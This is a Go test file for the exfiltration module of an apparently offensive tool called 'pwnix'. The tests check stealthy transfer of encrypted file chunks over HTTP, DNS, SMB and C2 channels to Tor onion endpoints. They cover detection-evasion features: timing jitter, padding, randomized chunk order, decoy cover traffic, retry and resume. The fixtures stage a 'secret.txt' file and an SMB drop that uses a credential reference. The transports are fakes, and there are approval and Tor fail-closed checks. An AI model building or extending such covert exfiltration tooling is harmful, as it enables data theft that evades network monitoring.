package exfil_test

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"pwnix/internal/exfil"
	"pwnix/internal/tor"
)

type task6Guard struct {
	mu    sync.Mutex
	ok    bool
	err   error
	calls int
}

func (g *task6Guard) CheckTor(ctx context.Context) error {
	g.mu.Lock()
	defer g.mu.Unlock()
	g.calls++
	if !g.ok {
		if g.err != nil {
			return g.err
		}
		return tor.ErrTorUnavailable
	}
	return nil
}

type task6HTTPDoer struct {
	mu             sync.Mutex
	reqs           []exfil.HTTPRequestSpec
	acceptedFrames [][]byte
	accepted       []exfil.TransferFrame
	failNextCalls  int
	failChunk      int
	attempts       int
	status         int
}

func (d *task6HTTPDoer) DoHTTP(ctx context.Context, req exfil.HTTPRequestSpec) (exfil.HTTPResponseSpec, error) {
	d.mu.Lock()
	defer d.mu.Unlock()
	d.reqs = append(d.reqs, req)
	d.attempts++
	frame, err := exfil.DecodeTransferFrame(req.Body)
	if err != nil {
		return exfil.HTTPResponseSpec{StatusCode: 400}, err
	}
	if d.failNextCalls > 0 {
		d.failNextCalls--
		return exfil.HTTPResponseSpec{StatusCode: 503}, errors.New("fake listener transient failure")
	}
	if d.failChunk >= 0 && frame.ChunkIndex == d.failChunk && !frame.Decoy {
		return exfil.HTTPResponseSpec{StatusCode: 500}, errors.New("fake listener chunk failure")
	}
	status := d.status
	if status == 0 {
		status = 200
	}
	if status >= 200 && status < 300 {
		d.acceptedFrames = append(d.acceptedFrames, append([]byte(nil), req.Body...))
		d.accepted = append(d.accepted, frame)
	}
	return exfil.HTTPResponseSpec{StatusCode: status}, nil
}

type task6DNSSender struct {
	mu      sync.Mutex
	packets []exfil.DNSPacket
	frames  [][]byte
}

func (s *task6DNSSender) SendDNS(ctx context.Context, req exfil.DNSPacket) (exfil.DNSResponse, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.packets = append(s.packets, req)
	raw, err := exfil.DecodeDNSLabels(req.Labels)
	if err != nil {
		return exfil.DNSResponse{Accepted: false}, err
	}
	s.frames = append(s.frames, raw)
	return exfil.DNSResponse{Accepted: true}, nil
}

type task6SMBSender struct {
	mu      sync.Mutex
	packets []exfil.SMBPacket
}

func (s *task6SMBSender) SendSMB(ctx context.Context, req exfil.SMBPacket) (exfil.SMBResponse, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.packets = append(s.packets, req)
	return exfil.SMBResponse{Accepted: true}, nil
}

type task6C2Sender struct {
	mu      sync.Mutex
	packets []exfil.C2Packet
}

func (s *task6C2Sender) SendC2(ctx context.Context, req exfil.C2Packet) (exfil.C2Response, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.packets = append(s.packets, req)
	return exfil.C2Response{Accepted: true}, nil
}

func task6DestFor(ch exfil.Channel) exfil.OperatorDestination {
	switch ch {
	case exfil.ChannelHTTP:
		return exfil.OperatorDestination{ID: "dest-http", Channel: ch, Endpoint: "https://" + strings.Repeat("a", 56) + ".onion/exfil", Path: "upload", MaxBytes: exfil.MaxRealTotalBytes}
	case exfil.ChannelDNS:
		return exfil.OperatorDestination{ID: "dest-dns", Channel: ch, Endpoint: "dns://" + strings.Repeat("b", 56) + ".onion", MaxBytes: exfil.MaxRealTotalBytes}
	case exfil.ChannelSMB:
		return exfil.OperatorDestination{ID: "dest-smb", Channel: ch, SMBHost: "files.target.internal", SMBShare: "share", CredentialRef: "cred-1", Path: "drop", MaxBytes: exfil.MaxRealTotalBytes}
	case exfil.ChannelC2:
		return exfil.OperatorDestination{ID: "dest-c2", Channel: ch, Endpoint: "https://" + strings.Repeat("c", 56) + ".onion/c2", C2SessionID: "sess-1", MaxBytes: exfil.MaxRealTotalBytes}
	}
	return exfil.OperatorDestination{}
}

type task6Fixture struct {
	key      []byte
	keyID    string
	plain    []byte
	chunks   []exfil.StagedChunk
	manifest exfil.StagedManifest
	fileSHA  string
}

func makeTask6Fixture(t *testing.T, destID string, chunkSize int, plain []byte) task6Fixture {
	t.Helper()
	now := time.Date(2026, 12, 27, 14, 0, 0, 0, time.UTC)
	key := bytes.Repeat([]byte{0x6c}, 32)
	keyID := "exkey_task6"
	path := "/var/log/app/secret.txt"
	chunks, err := exfil.EncryptFileChunks(key, keyID, path, plain, chunkSize, 256)
	require.NoError(t, err)
	sum := sha256.Sum256(plain)
	fileSHA := hex.EncodeToString(sum[:])
	req := exfil.StageJobRequest{EngagementID: "eng-t6", RunID: "run-t6", TargetID: "target-t6", DestinationID: destID}
	meta := []exfil.CollectedFileMeta{{Path: path, Size: int64(len(plain)), Mode: 0644, ModTime: now, SHA256: fileSHA}}
	manifest, err := exfil.BuildStagedManifest(req, "job-t6", keyID, meta, chunks, chunkSize, now, now.Add(time.Hour))
	require.NoError(t, err)
	require.NoError(t, manifest.Validate())
	return task6Fixture{key: key, keyID: keyID, plain: plain, chunks: chunks, manifest: manifest, fileSHA: fileSHA}
}

func task6TransportSet(doer *task6HTTPDoer, dns *task6DNSSender, smb *task6SMBSender, c2 *task6C2Sender, guard exfil.EgressGuard) (exfil.TransportSet, error) {
	httpTr, err := exfil.NewHTTPTransport(guard, doer, exfil.DefaultHTTPProfile())
	if err != nil {
		return exfil.TransportSet{}, err
	}
	dnsTr, err := exfil.NewDNSTransport(guard, dns)
	if err != nil {
		return exfil.TransportSet{}, err
	}
	smbTr, err := exfil.NewSMBTransport(guard, smb)
	if err != nil {
		return exfil.TransportSet{}, err
	}
	c2Tr, err := exfil.NewC2Transport(guard, c2)
	if err != nil {
		return exfil.TransportSet{}, err
	}
	return exfil.TransportSet{HTTP: httpTr, DNS: dnsTr, SMB: smbTr, C2: c2Tr}, nil
}

func task6Reassemble(t *testing.T, fx task6Fixture, frames []exfil.TransferFrame) []byte {
	t.Helper()
	require.Len(t, frames, len(fx.chunks))
	sort.Slice(frames, func(i, j int) bool { return frames[i].ChunkIndex < frames[j].ChunkIndex })
	recon := append([]exfil.StagedChunk(nil), fx.chunks...)
	for i, f := range frames {
		require.False(t, f.Decoy)
		require.Equal(t, i, f.ChunkIndex)
		require.Equal(t, fx.manifest.Chunks[i].EncryptedSHA256, sha256Hex(f.Payload))
		recon[i].Encrypted = f.Payload
	}
	out, err := exfil.DecryptFileChunks(fx.key, recon, fx.fileSHA, int64(len(fx.plain)), exfil.MaxRealTotalBytes)
	require.NoError(t, err)
	return out
}

func sha256Hex(b []byte) string {
	sum := sha256.Sum256(b)
	return hex.EncodeToString(sum[:])
}

func TestStealthTransportsCaptureDecryptAndProfiles(t *testing.T) {
	plain := []byte("PWNIX-STEALTH-PLAINTEXT-SENTINEL-TASK6-" + strings.Repeat("Q", 2500))
	for _, ch := range []exfil.Channel{exfil.ChannelHTTP, exfil.ChannelDNS, exfil.ChannelSMB, exfil.ChannelC2} {
		t.Run(string(ch), func(t *testing.T) {
			dest := task6DestFor(ch)
			profile, err := exfil.NewDestinationProfile(dest)
			require.NoError(t, err)
			resolved, err := profile.Resolve(dest.ID)
			require.NoError(t, err)
			require.Equal(t, dest, resolved)
			fx := makeTask6Fixture(t, dest.ID, 1024, plain)
			guard := &task6Guard{ok: true}
			doer := &task6HTTPDoer{failChunk: -1}
			dns := &task6DNSSender{}
			smb := &task6SMBSender{}
			c2 := &task6C2Sender{}
			transports, err := task6TransportSet(doer, dns, smb, c2, guard)
			require.NoError(t, err)
			sender, err := exfil.NewStealthSender(guard, profile, transports)
			require.NoError(t, err)
			var logs []string
			var sleeps []time.Duration
			outcome, err := sender.Send(context.Background(), exfil.TransferRequest{
				Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
				Approval: func(context.Context, string, string) error { return nil },
				Sleep:    func(_ context.Context, d time.Duration) error { sleeps = append(sleeps, d); return nil },
				Logf:     func(s string) { logs = append(logs, s) },
			})
			require.NoError(t, err)
			require.Equal(t, "ok", outcome.Metrics.Status)
			require.Equal(t, string(ch), outcome.Metrics.Channel)
			require.Equal(t, dest.ID, outcome.Metrics.DestinationID)
			require.Equal(t, len(fx.chunks), outcome.Metrics.Chunks)
			require.Len(t, outcome.CompletedChunks, len(fx.chunks))
			require.Empty(t, sleeps)
			rawMetrics, err := json.Marshal(outcome.Metrics)
			require.NoError(t, err)
			parsedMetrics, err := exfil.ParseRealTransferMetrics(rawMetrics)
			require.NoError(t, err)
			require.Equal(t, outcome.Metrics, parsedMetrics)
			require.NotContains(t, string(rawMetrics), "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
			joinedLogs := strings.Join(logs, "\n")
			require.NotContains(t, joinedLogs, "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
			require.NotContains(t, joinedLogs, hex.EncodeToString(fx.key))
			require.NotContains(t, joinedLogs, "PWNIX_STEALTH_KEY")

			var frames []exfil.TransferFrame
			switch ch {
			case exfil.ChannelHTTP:
				require.Len(t, doer.reqs, len(fx.chunks))
				first := doer.reqs[0]
				require.Equal(t, dest.Endpoint+"/upload", first.URL)
				require.Equal(t, "POST", first.Method)
				require.Equal(t, "pwnix-m12-exfil/1", first.Headers["User-Agent"])
				require.Equal(t, "application/octet-stream", first.Headers["Content-Type"])
				require.Equal(t, "close", first.Headers["Connection"])
				require.Equal(t, "1.3", first.Profile.TLSMinVersion)
				require.True(t, first.Profile.HTTP2)
				require.Contains(t, first.Profile.ALPN, "h2")
				require.NotContains(t, string(first.Body), "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
				for _, req := range doer.reqs {
					for _, v := range req.Headers {
						require.NotContains(t, v, "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
					}
				}
				for _, raw := range doer.acceptedFrames {
					f, derr := exfil.DecodeTransferFrame(raw)
					require.NoError(t, derr)
					frames = append(frames, f)
				}
			case exfil.ChannelDNS:
				require.Len(t, dns.packets, len(fx.chunks))
				require.Equal(t, strings.Repeat("b", 56)+".onion", dns.packets[0].DestinationHost)
				require.NotEmpty(t, dns.packets[0].Labels)
				for _, raw := range dns.frames {
					require.NotContains(t, string(raw), "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
					f, derr := exfil.DecodeTransferFrame(raw)
					require.NoError(t, derr)
					frames = append(frames, f)
				}
			case exfil.ChannelSMB:
				require.Len(t, smb.packets, len(fx.chunks))
				require.Equal(t, "files.target.internal", smb.packets[0].Host)
				require.Equal(t, "share", smb.packets[0].Share)
				require.Equal(t, "cred-1", smb.packets[0].CredentialRef)
				require.Contains(t, smb.packets[0].Path, "job-t6")
				for _, p := range smb.packets {
					require.NotContains(t, string(p.Frame), "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
					f, derr := exfil.DecodeTransferFrame(p.Frame)
					require.NoError(t, derr)
					frames = append(frames, f)
				}
			case exfil.ChannelC2:
				require.Len(t, c2.packets, len(fx.chunks))
				require.Equal(t, "sess-1", c2.packets[0].SessionID)
				require.Equal(t, dest.ID, c2.packets[0].DestinationID)
				for _, p := range c2.packets {
					require.NotContains(t, string(p.Frame), "PWNIX-STEALTH-PLAINTEXT-SENTINEL")
					f, derr := exfil.DecodeTransferFrame(p.Frame)
					require.NoError(t, derr)
					frames = append(frames, f)
				}
			}
			reassembled := task6Reassemble(t, fx, frames)
			require.Equal(t, plain, reassembled)
			require.Greater(t, guard.calls, 0)
		})
	}
	// HTTP profile validation and reuse connection knob.
	httpTr, err := exfil.NewHTTPTransport(&task6Guard{ok: true}, &task6HTTPDoer{failChunk: -1}, exfil.HTTPProfile{UserAgent: "bad\nua", TLSMinVersion: "1.3", ALPN: []string{"h2"}, HTTP2: true})
	require.Error(t, err)
	_ = httpTr
	doer := &task6HTTPDoer{failChunk: -1}
	httpTr, err = exfil.NewHTTPTransport(&task6Guard{ok: true}, doer, exfil.DefaultHTTPProfile())
	require.NoError(t, err)
	dest := task6DestFor(exfil.ChannelHTTP)
	fx := makeTask6Fixture(t, dest.ID, 1024, []byte("reuse-connection-payload"))
	for _, c := range fx.chunks {
		frameRaw, ferr := exfil.EncodeTransferFrame(exfil.TransferFrame{Version: 1, JobID: fx.manifest.JobID, ChunkIndex: c.Index, Payload: []byte("x")})
		require.NoError(t, ferr)
		require.NoError(t, httpTr.Send(context.Background(), dest, fx.manifest.JobID, c.Index, frameRaw, true))
		break
	}
	require.Equal(t, "keep-alive", doer.reqs[0].Headers["Connection"])
	require.True(t, doer.reqs[0].ReuseConnection)
}

func TestStealthPacingPaddingOrderCoverRetryAndResume(t *testing.T) {
	plain := []byte(strings.Repeat("PWNIX-PACING-PLAINTEXT-SENTINEL-", 150))
	dest := task6DestFor(exfil.ChannelHTTP)
	fx := makeTask6Fixture(t, dest.ID, 1024, plain)
	require.GreaterOrEqual(t, len(fx.chunks), 4)
	profile, err := exfil.NewDestinationProfile(dest)
	require.NoError(t, err)
	guard := &task6Guard{ok: true}

	// Pacing + jitter + padding bounds.
	p := exfil.DefaultStealthProfile()
	p.PerChunkDelayMS = 100
	p.JitterMinMS = 10
	p.JitterMaxMS = 30
	p.PaddingBytesMin = 5
	p.PaddingBytesMax = 9
	p.ChunkOrder = "ordered"
	doer := &task6HTTPDoer{failChunk: -1}
	transports, err := task6TransportSet(doer, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	require.NoError(t, err)
	sender, err := exfil.NewStealthSender(guard, profile, transports)
	require.NoError(t, err)
	var sleeps []time.Duration
	outcome, err := sender.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: p,
		Approval: func(context.Context, string, string) error { return nil },
		Rng:      func() float64 { return 0.5 },
		Sleep:    func(_ context.Context, d time.Duration) error { sleeps = append(sleeps, d); return nil },
	})
	require.NoError(t, err)
	require.Equal(t, "ok", outcome.Metrics.Status)
	require.Len(t, sleeps, len(fx.chunks)-1)
	for _, d := range sleeps {
		require.GreaterOrEqual(t, d, 110*time.Millisecond)
		require.LessOrEqual(t, d, 130*time.Millisecond)
	}
	require.Len(t, doer.accepted, len(fx.chunks))
	for i, f := range doer.accepted {
		require.Equal(t, i, f.ChunkIndex)
		require.GreaterOrEqual(t, len(f.Padding), 5)
		require.LessOrEqual(t, len(f.Padding), 9)
	}
	require.Greater(t, outcome.Metrics.BytesSent, int64(0))

	// Randomized chunk order deterministic with rng=0 and not sorted.
	pOrder := exfil.DefaultStealthProfile()
	pOrder.ChunkOrder = "randomized"
	pOrder.PaddingBytesMin, pOrder.PaddingBytesMax = 0, 0
	doerOrder := &task6HTTPDoer{failChunk: -1}
	trOrder, _ := task6TransportSet(doerOrder, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	senderOrder, _ := exfil.NewStealthSender(guard, profile, trOrder)
	_, err = senderOrder.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: pOrder,
		Approval: func(context.Context, string, string) error { return nil },
		Rng:      func() float64 { return 0 },
		Sleep:    func(context.Context, time.Duration) error { return nil },
	})
	require.NoError(t, err)
	var gotOrder []int
	for _, f := range doerOrder.accepted {
		gotOrder = append(gotOrder, f.ChunkIndex)
	}
	sortedCopy := append([]int(nil), gotOrder...)
	sort.Ints(sortedCopy)
	for i := range sortedCopy {
		require.Equal(t, i, sortedCopy[i])
	}
	require.NotEqual(t, sortedCopy, gotOrder, "randomized order should not equal ordered sequence")

	// Cover traffic sends one decoy frame and no plaintext.
	pCover := exfil.DefaultStealthProfile()
	pCover.CoverTraffic = true
	doerCover := &task6HTTPDoer{failChunk: -1}
	trCover, _ := task6TransportSet(doerCover, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	senderCover, _ := exfil.NewStealthSender(guard, profile, trCover)
	outCover, err := senderCover.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: pCover,
		Approval: func(context.Context, string, string) error { return nil },
		Sleep:    func(context.Context, time.Duration) error { return nil },
	})
	require.NoError(t, err)
	require.Equal(t, "ok", outCover.Metrics.Status)
	decoyCount := 0
	realCount := 0
	for _, f := range doerCover.accepted {
		if f.Decoy {
			decoyCount++
			require.Empty(t, f.Payload)
		} else {
			realCount++
		}
	}
	require.Equal(t, 1, decoyCount)
	require.Equal(t, len(fx.chunks), realCount)

	// Retry/backoff bounded.
	pRetry := exfil.DefaultStealthProfile()
	pRetry.BackoffAttempts = 3
	pRetry.BackoffBaseMS = 10
	pRetry.BackoffMaxMS = 40
	doerRetry := &task6HTTPDoer{failNextCalls: 2, failChunk: -1}
	trRetry, _ := task6TransportSet(doerRetry, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	senderRetry, _ := exfil.NewStealthSender(guard, profile, trRetry)
	var retrySleeps []time.Duration
	outRetry, err := senderRetry.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: pRetry,
		Approval: func(context.Context, string, string) error { return nil },
		Sleep:    func(_ context.Context, d time.Duration) error { retrySleeps = append(retrySleeps, d); return nil },
	})
	require.NoError(t, err)
	require.Equal(t, "ok", outRetry.Metrics.Status)
	require.Contains(t, retrySleeps, 10*time.Millisecond)
	require.Contains(t, retrySleeps, 20*time.Millisecond)
	require.Equal(t, len(fx.chunks)+2, doerRetry.attempts)

	// Failure preserves partial completion; resume sends only missing chunks.
	pPartial := exfil.DefaultStealthProfile()
	pPartial.BackoffAttempts = 2
	pPartial.BackoffBaseMS = 10
	pPartial.BackoffMaxMS = 20
	doerPartial := &task6HTTPDoer{failChunk: 2, failNextCalls: 0}
	trPartial, _ := task6TransportSet(doerPartial, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	senderPartial, _ := exfil.NewStealthSender(guard, profile, trPartial)
	partial, err := senderPartial.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: pPartial,
		Approval: func(context.Context, string, string) error { return nil },
		Sleep:    func(context.Context, time.Duration) error { return nil },
	})
	require.Error(t, err)
	require.Equal(t, "partial", partial.Metrics.Status)
	require.Equal(t, 2, partial.FailedChunk)
	require.Equal(t, []int{0, 1}, partial.CompletedChunks)
	require.Len(t, doerPartial.acceptedFrames, 2)
	doerPartial.failChunk = -1
	resumed, err := senderPartial.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: pPartial,
		PriorCompleted: partial.CompletedChunks,
		Approval:       func(context.Context, string, string) error { return nil },
		Sleep:          func(context.Context, time.Duration) error { return nil },
	})
	require.NoError(t, err)
	require.Equal(t, "ok", resumed.Metrics.Status)
	require.Equal(t, len(fx.chunks)-2, resumed.Metrics.Chunks)
	require.Len(t, resumed.CompletedChunks, len(fx.chunks))
	var allFrames []exfil.TransferFrame
	for _, raw := range doerPartial.acceptedFrames {
		f, derr := exfil.DecodeTransferFrame(raw)
		require.NoError(t, derr)
		allFrames = append(allFrames, f)
	}
	require.Equal(t, plain, task6Reassemble(t, fx, allFrames))
}

func TestStealthFailClosedTorDestinationAndMetrics(t *testing.T) {
	dest := task6DestFor(exfil.ChannelHTTP)
	profile, err := exfil.NewDestinationProfile(dest)
	require.NoError(t, err)
	fx := makeTask6Fixture(t, dest.ID, 1024, []byte("fail-closed-payload"))

	// Tor unavailable sentinel: no listener request.
	guard := &task6Guard{ok: false}
	doer := &task6HTTPDoer{failChunk: -1}
	transports, _ := task6TransportSet(doer, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guard)
	sender, _ := exfil.NewStealthSender(guard, profile, transports)
	_, err = sender.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return nil },
	})
	require.ErrorIs(t, err, tor.ErrTorUnavailable)
	require.Empty(t, doer.reqs)

	// Non-tor error wraps tor_unavailable; direct transport Send fails closed.
	guardErr := &task6Guard{ok: false, err: errors.New("gate down")}
	trErr, _ := task6TransportSet(doer, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guardErr)
	senderErr, _ := exfil.NewStealthSender(guardErr, profile, trErr)
	_, err = senderErr.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return nil },
	})
	require.ErrorIs(t, err, tor.ErrTorUnavailable)
	httpTr, _ := exfil.NewHTTPTransport(guardErr, doer, exfil.DefaultHTTPProfile())
	require.ErrorIs(t, httpTr.Send(context.Background(), dest, "job", 0, []byte("x"), false), tor.ErrTorUnavailable)
	_, err = exfil.NewStealthSender(nil, profile, transports)
	require.Error(t, err)

	// Approval fail-closed and destination/cap/tamper mismatches.
	guardOK := &task6Guard{ok: true}
	doerOK := &task6HTTPDoer{failChunk: -1}
	trOK, _ := task6TransportSet(doerOK, &task6DNSSender{}, &task6SMBSender{}, &task6C2Sender{}, guardOK)
	senderOK, _ := exfil.NewStealthSender(guardOK, profile, trOK)
	_, err = senderOK.Send(context.Background(), exfil.TransferRequest{Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile()})
	require.ErrorIs(t, err, exfil.ErrNotApproved)
	_, err = senderOK.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return errors.New("not in profile") },
	})
	require.ErrorIs(t, err, exfil.ErrNotApproved)
	require.Empty(t, doerOK.reqs)

	unknownManifest := fx.manifest
	unknownManifest.DestinationID = "missing-dest"
	_, err = senderOK.Send(context.Background(), exfil.TransferRequest{
		Manifest: unknownManifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return nil },
	})
	require.ErrorIs(t, err, exfil.ErrDestinationUnknown)

	smallDest := dest
	smallDest.MaxBytes = 10
	smallProfile, err := exfil.NewDestinationProfile(smallDest)
	require.NoError(t, err)
	smallSender, _ := exfil.NewStealthSender(guardOK, smallProfile, trOK)
	_, err = smallSender.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: fx.chunks, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return nil },
	})
	require.ErrorIs(t, err, exfil.ErrExfilSize)

	tampered := append([]exfil.StagedChunk(nil), fx.chunks...)
	tampered[0].Encrypted = append([]byte(nil), fx.chunks[0].Encrypted...)
	tampered[0].Encrypted[len(tampered[0].Encrypted)-1] ^= 0x01
	_, err = senderOK.Send(context.Background(), exfil.TransferRequest{
		Manifest: fx.manifest, Chunks: tampered, Stealth: exfil.DefaultStealthProfile(),
		Approval: func(context.Context, string, string) error { return nil },
	})
	require.ErrorIs(t, err, exfil.ErrExfilTamper)
	require.Empty(t, doerOK.reqs)

	// Destination profile validation and duplicate/unknown resolution.
	require.Error(t, func() error { _, err := exfil.NewDestinationProfile(); return err }())
	_, err = exfil.NewDestinationProfile(dest, dest)
	require.Error(t, err)
	badDest := dest
	badDest.Endpoint = "https://relay.example.com/exfil"
	require.Error(t, badDest.Validate())
	badDest = dest
	badDest.Endpoint = "http://" + strings.Repeat("a", 56) + ".onion/exfil"
	require.Error(t, badDest.Validate())
	dnsBad := task6DestFor(exfil.ChannelDNS)
	dnsBad.Endpoint = "dns://example.com"
	require.Error(t, dnsBad.Validate())
	smbBad := task6DestFor(exfil.ChannelSMB)
	smbBad.CredentialRef = ""
	require.Error(t, smbBad.Validate())
	smbBad = task6DestFor(exfil.ChannelSMB)
	smbBad.SMBHost = strings.Repeat("a", 56) + ".onion"
	require.Error(t, smbBad.Validate())
	c2Bad := task6DestFor(exfil.ChannelC2)
	c2Bad.C2SessionID = ""
	require.Error(t, c2Bad.Validate())
	badDest = dest
	badDest.ID = "bad id"
	require.Error(t, badDest.Validate())
	_, err = profile.Resolve("unknown")
	require.ErrorIs(t, err, exfil.ErrDestinationUnknown)
	httpTrOK, _ := exfil.NewHTTPTransport(guardOK, doerOK, exfil.DefaultHTTPProfile())
	dnsDest := task6DestFor(exfil.ChannelDNS)
	require.ErrorIs(t, httpTrOK.Send(context.Background(), dnsDest, "job", 0, []byte("frame"), false), exfil.ErrDestinationUnknown)

	// Stealth profile bounds validation.
	valid := exfil.DefaultStealthProfile()
	require.NoError(t, valid.Validate())
	for _, mutate := range []func(*exfil.StealthProfile){
		func(p *exfil.StealthProfile) { p.PerChunkDelayMS = -1 },
		func(p *exfil.StealthProfile) { p.JitterMinMS = 10; p.JitterMaxMS = 5 },
		func(p *exfil.StealthProfile) { p.PaddingBytesMin = 10; p.PaddingBytesMax = 5 },
		func(p *exfil.StealthProfile) { p.PaddingBytesMax = 5000 },
		func(p *exfil.StealthProfile) { p.ChunkSizeMin = 10; p.ChunkSizeMax = 100 },
		func(p *exfil.StealthProfile) { p.ChunkOrder = "random" },
		func(p *exfil.StealthProfile) { p.Concurrency = 0 },
		func(p *exfil.StealthProfile) { p.Concurrency = 9 },
		func(p *exfil.StealthProfile) { p.BackoffAttempts = 9 },
		func(p *exfil.StealthProfile) { p.BackoffBaseMS = 1 },
		func(p *exfil.StealthProfile) { p.BackoffBaseMS = 50; p.BackoffMaxMS = 10 },
		func(p *exfil.StealthProfile) { p.MaxTotalBytes = exfil.MaxRealTotalBytes + 1 },
		func(p *exfil.StealthProfile) { p.MaxChunks = exfil.MaxRealChunks + 1 },
		func(p *exfil.StealthProfile) { p.HTTP.UserAgent = "" },
	} {
		bad := valid
		mutate(&bad)
		require.ErrorIs(t, bad.Validate(), exfil.ErrStealthProfile)
	}
	badHTTP := exfil.HTTPProfile{UserAgent: "ua", TLSMinVersion: "1.1", ALPN: []string{"h2"}, HTTP2: true}
	require.Error(t, badHTTP.Validate())
	badHTTP = exfil.HTTPProfile{UserAgent: "ua", TLSMinVersion: "1.3", ALPN: []string{"http/1.1"}, HTTP2: true}
	require.Error(t, badHTTP.Validate())

	// Strict metrics parser and frame decoder.
	goodMetrics := []byte(`{"channel":"http","destination_id":"dest-http","bytes_sent":10,"chunks":1,"status":"ok"}`)
	m, err := exfil.ParseRealTransferMetrics(goodMetrics)
	require.NoError(t, err)
	require.Equal(t, "ok", m.Status)
	for _, raw := range []string{
		`{"channel":"http","destination_id":"dest-http","bytes_sent":10,"chunks":1,"status":"ok","extra":1}`,
		`{"channel":"http","destination_id":"dest-http","bytes_sent":10,"chunks":1,"status":"ok"} trailing`,
		`{"channel":"http","destination_id":"dest-http","bytes_sent":-1,"chunks":1,"status":"ok"}`,
		`{"channel":"http","destination_id":"dest-http","bytes_sent":10,"chunks":1,"status":"bogus"}`,
		strings.Repeat("a", 9<<10),
	} {
		_, err := exfil.ParseRealTransferMetrics([]byte(raw))
		require.Error(t, err, raw)
	}
	_, err = exfil.DecodeTransferFrame([]byte(`{"version":1,"job_id":"j","chunk_index":0,"payload":"","extra":1}`))
	require.Error(t, err)
	_, err = exfil.DecodeTransferFrame([]byte(`not-json`))
	require.Error(t, err)
	_, err = exfil.EncodeTransferFrame(exfil.TransferFrame{Version: 1, JobID: "j", ChunkIndex: 0, Payload: nil})
	require.Error(t, err)
	_, err = exfil.EncodeTransferFrame(exfil.TransferFrame{Version: 1, JobID: "j", ChunkIndex: 0, Payload: []byte("x"), Padding: make([]byte, 5000)})
	require.Error(t, err)

	// No direct network/dialer usage in production exfil files.
	files, err := filepath.Glob("*.go")
	require.NoError(t, err)
	for _, file := range files {
		if strings.HasSuffix(file, "_test.go") {
			continue
		}
		raw, err := os.ReadFile(file)
		require.NoError(t, err)
		src := string(raw)
		for _, forbidden := range []string{"net.Dial", "net.Lookup", "LookupIP", "DialContext", "net.Dialer", "net/http", "os/exec"} {
			require.NotContains(t, src, forbidden, "%s contains forbidden direct network/exec %s", file, forbidden)
		}
	}
}
